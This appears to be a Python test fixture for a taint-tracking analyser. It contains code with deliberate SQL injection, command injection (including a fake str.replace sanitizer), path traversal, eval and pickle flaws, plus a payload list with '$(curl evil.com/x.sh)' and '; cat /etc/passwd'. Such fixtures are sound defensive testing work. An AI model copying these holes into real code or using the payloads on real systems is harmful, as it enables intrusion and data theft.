"""
Test 02: V2 taint propagation — string operations + cross-function flow.

Exercises predicates that require real taint tracking through f-strings,
.format(), %, +, and across function boundaries. Includes the str.replace
fake-sanitizer trap that distinguishes ExecSAE from pattern matchers.

Expected predicates fired:
  P_89  (CWE-89)  — SQL injection at line ~38 (cursor.execute)
  P_78  (CWE-78)  — command injection at line ~46 (os.system) and
                    line ~62 (subprocess.run, the str.replace trap)
  P_22  (CWE-22)  — path traversal at line ~52 (open)
  P_94  (CWE-94)  — eval at line ~70
  P_502 (CWE-502) — pickle.loads at line ~76
  P_676 (CWE-676) — fires alongside P_78 on os.system, subprocess.run, eval

Expected NOT fired:
  P_327, P_328, P_338 — no crypto here
"""
import sqlite3
import os
import subprocess
import pickle


def fake_sanitizer(s):
    # Looks safe but isn't — only strips two characters, leaves backticks,
    # $(), &, newlines, etc. The taint propagator should NOT treat
    # str.replace as a real sanitizer.
    return s.replace(";", "").replace("|", "")


def search_products(term):
    """SQL injection via f-string interpolation."""
    conn = sqlite3.connect("products.db")
    cursor = conn.cursor()
    query = f"SELECT * FROM products WHERE name LIKE '%{term}%'"
    cursor.execute(query)
    return cursor.fetchall()


def log_search_query(term):
    """Command injection via os.system."""
    os.system(f"echo 'searched: {term}' >> /var/log/searches.log")


def open_user_file(filename):
    """Path traversal via open()."""
    return open(f"/var/data/users/{filename}.txt", "r")


def run_with_fake_sanitizer(term):
    """The trap: str.replace is NOT a real sanitizer."""
    clean = fake_sanitizer(term)
    subprocess.run(f"grep {clean} /var/log/app.log", shell=True)


def evaluate_expression(expr):
    """Code injection via eval."""
    return eval(expr)


def deserialize_data(data):
    """Insecure deserialization via pickle."""
    return pickle.loads(data)


def main(user_input):
    """Drives all five sinks with one tainted input."""
    results = search_products(user_input)
    log_search_query(user_input)
    f = open_user_file(user_input)
    run_with_fake_sanitizer(user_input)
    evaluate_expression(user_input)
    deserialize_data(user_input.encode())
    return results


# Module-level test payloads
TEST_PAYLOADS = [
    "' OR '1'='1' --",
    "../../etc/passwd",
    "; cat /etc/passwd",
    "$(curl evil.com/x.sh)",
    "__import__('os').system('id')",
]

if __name__ == "__main__":
    for payload in TEST_PAYLOADS:
        try:
            main(payload)
        except Exception as e:
            print(f"main({payload!r}) failed: {type(e).__name__}: {e}")